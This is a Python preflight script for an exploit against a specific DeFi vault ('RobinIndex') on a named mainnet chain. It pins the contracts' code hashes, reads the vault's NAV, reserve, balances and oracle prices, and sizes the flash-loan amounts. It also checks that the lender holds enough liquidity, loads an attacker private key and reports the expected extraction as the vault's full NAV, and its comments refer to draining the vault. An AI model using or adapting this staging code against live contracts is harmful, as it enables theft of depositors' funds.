#!/usr/bin/env python3
"""Read-only preflight for EX-200 RobinIndex. No keys needed; never prints secrets."""
import json, os, sys, time, requests
from eth_utils import keccak

RPC = os.environ.get("RPC_URL") or "https://rpc.mainnet.chain.robinhood.com"
VAULT="0xc3ce9C84E9E012A32dFf7B7B0E2d44A30A96477e"
REG="0x6b61Aa9576Eb6Cbb19ac6aB350519Ac37f9CCE79"
RBDX="0x1914C83bc4E8bB36EB8eaA36f866969Fd2252030"
MSFT="0xe93237C50D904957Cf27E7B1133b510C669c2e74"
NVDA="0xd0601CE157Db5bdC3162BbaC2a2C8aF5320D9EEC"
PM="0x8366a39CC670B4001A1121B8F6A443A643e40951"
VAULT_HASH="0x76e8fb0b0b8e4cb87b8c60eb480fb597f426c577cb3a334978c376112ae63cb7"
REG_HASH="0x82b7ecf14675cde8f0efa3feb4b1f15cb5b87b6dc2494a113397af51b6695f23"
TOKEN_HASH="0xf606b8363a0b21d9cd998d8f4023f29e61fee1d8d2db51353efd5662d73f3d99"

def rpc(m,p):
    r=requests.post(RPC,json={"jsonrpc":"2.0","id":1,"method":m,"params":p},timeout=40)
    return r.json()
def sel(s): return "0x"+keccak(text=s).hex()[:8]
def enc_addr(a): return "0"*24+a[2:].lower()
def enc_u(x): return hex(int(x))[2:].rjust(64,"0")
def call(to,data): return rpc("eth_call",[{"to":to,"data":data},"latest"])
def u(r): return int(r["result"],16) if "result" in r else None

def main():
    chain=int(rpc("eth_chainId",[])["result"],16)
    assert chain==4663, f"chain {chain} != 4663"
    for name,a in [("vault",VAULT),("registry",REG),("rbdx",RBDX)]:
        c=rpc("eth_getCode",[a,"latest"]).get("result","0x")
        h="0x"+keccak(bytes.fromhex(c[2:])).hex() if len(c)>2 else "0x"
        exp={"vault":VAULT_HASH,"registry":REG_HASH,"rbdx":TOKEN_HASH}[name]
        assert h==exp, f"{name} codehash changed: {h} != {exp}"
    nav=u(call(VAULT,sel("nav()")))
    reb=u(call(VAULT,sel("rebateReserve()")))
    paused=u(call(VAULT,sel("paused()")))
    msft_vault=u(call(MSFT,sel("balanceOf(address)")+enc_addr(VAULT)))
    navda=call(NVDA,sel("balanceOf(address)")+enc_addr(VAULT))
    if navda.get("result","0x") not in ("0x", "0x"+"0"*64):
        print("NOTE: vault already holds NVDA balance; exploit starting state differs", file=sys.stderr)
    price_m=u(call(REG,sel("priceOf(address)")+enc_addr(MSFT)))
    price_x=u(call(REG,sel("priceOf(address)")+enc_addr(NVDA)))
    assert paused==0, "vault paused"
    assert nav>0 and msft_vault>0, "vault MSFT empty (already drained?)"
    assert reb>nav, f"reserve/NAV invariant changed: reb={reb} nav={nav}"
    A=(12_973_000_000_000_000_000*10**18)//price_m
    B=(100_000_000_000_000*10**18)//price_x
    pm_msft=u(call(MSFT,sel("balanceOf(address)")+enc_addr(PM)))
    assert pm_msft>=A, "PoolManager MSFT balance below needed flash amount"
    sender=os.environ.get("PRIVATE_KEY")
    attacker=os.environ.get("ATTACKER","0x000000000000000000000000000000000000bEEF")
    has_dust=None
    if sender:
        try:
            from eth_account import Account
            attacker=Account.from_key(sender).address
            has_dust=u(call(NVDA,sel("balanceOf(address)")+enc_addr(attacker)))>=B
        except Exception:
            pass
    out={"chainId":chain,"block":int(rpc("eth_blockNumber",[])["result"],16),
         "vault_codehash_ok":True,"nav_wei":nav,"rebateReserve_wei":reb,"rebate_over_nav":reb/nav,
         "msft_balance_vault_raw":msft_vault,"msft_price_wei":price_m,"nvda_price_wei":price_x,
         "A_msft_raw":A,"B_nvda_raw":B,"poolManager_msft_balance_raw":pm_msft,
         "attacker":attacker,"attacker_has_nvda_dust":has_dust,
         "expected_gross_extraction_usd_approx":nav/1e18}
    print(json.dumps(out,indent=2))
    return 0

if __name__=="__main__":
    raise SystemExit(main())
